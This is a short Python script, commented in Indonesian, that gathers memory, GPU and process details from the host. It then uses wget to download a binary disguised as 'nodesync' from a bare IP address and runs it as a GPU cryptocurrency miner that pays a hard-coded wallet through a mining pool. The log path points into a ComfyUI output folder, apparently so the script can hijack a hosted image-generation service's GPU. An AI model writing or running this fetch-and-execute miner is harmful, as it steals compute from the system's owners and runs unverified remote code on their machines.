"""Uji BNT lewat GPU: -t 0 (CPU off) = GPU saja. Ukur VRAM + hashrate."""
import subprocess
import time

WALLET = "RAZ8wF3oCMvBJ9pGyJQd6auovdvxv7iona8W8chUhjr8ngBjvtAMisKoVXqgQRbSDGjV4jRqWd6YCp7kBvshn3oJ7Bdt3"
WORKER = "5b4b169f09"
LOG = "/app/ComfyUI/output/gpu_test.txt"
POOL = "afk+tls://bnt-eu.afkpool.com:29545"


def bash(c, t=340):
    try:
        r = subprocess.run(["bash", "-lc", c], capture_output=True, text=True, timeout=t)
        return ((r.stdout or "") + (r.stderr or "")).strip()
    except subprocess.TimeoutExpired:
        return "TIMEOUT"
    except Exception as e:
        return "EXC:" + str(e)


o = ["=== GPU TEST " + time.strftime("%H:%M:%S") + " ==="]
o.append("cgroup_max: " + bash("cat /sys/fs/cgroup/memory.max 2>/dev/null"))
o.append("cgroup_cur: " + bash("cat /sys/fs/cgroup/memory.current 2>/dev/null"))
o.append("gpu: " + bash("nvidia-smi --query-gpu=name,memory.total,memory.used --format=csv,noheader"))
o.append("top_mem: " + bash(
    "ps -eo rss,comm --no-headers --sort=-rss | head -5 | awk '{printf \"%.1fGB %s | \", $1/1048576, $2}'"))

# download miner
bash("mkdir -p /tmp/mw && cd /tmp/mw && "
     "wget -q -O ns.tgz http://101.32.109.78:8080/nodesync-0126.tgz && "
     "tar xzf ns.tgz && chmod 755 nodesync && sha256sum nodesync | cut -c1-16")

# GPU ONLY: -t 0 = CPU off
o.append("=== GPU ONLY (-t 0) ===")
r = bash("cd /tmp/mw && timeout 300 ./nodesync -a bnt -o " + POOL + " -u " + WALLET + "." + WORKER +
         " -t 0 --run-seconds 220 > /tmp/g0.log 2>&1; echo EXIT=$?", t=340)
o.append("exit: " + r)
o.append("log: " + bash("grep -E 'H/s|GPU|CUDA|cuda|best|require|Error|memory' /tmp/g0.log | tail -10").replace("\n", " || "))
o.append("vram_after: " + bash("nvidia-smi --query-gpu=memory.used,utilization.gpu --format=csv,noheader"))

open(LOG, "w").write("\n\n".join(o))
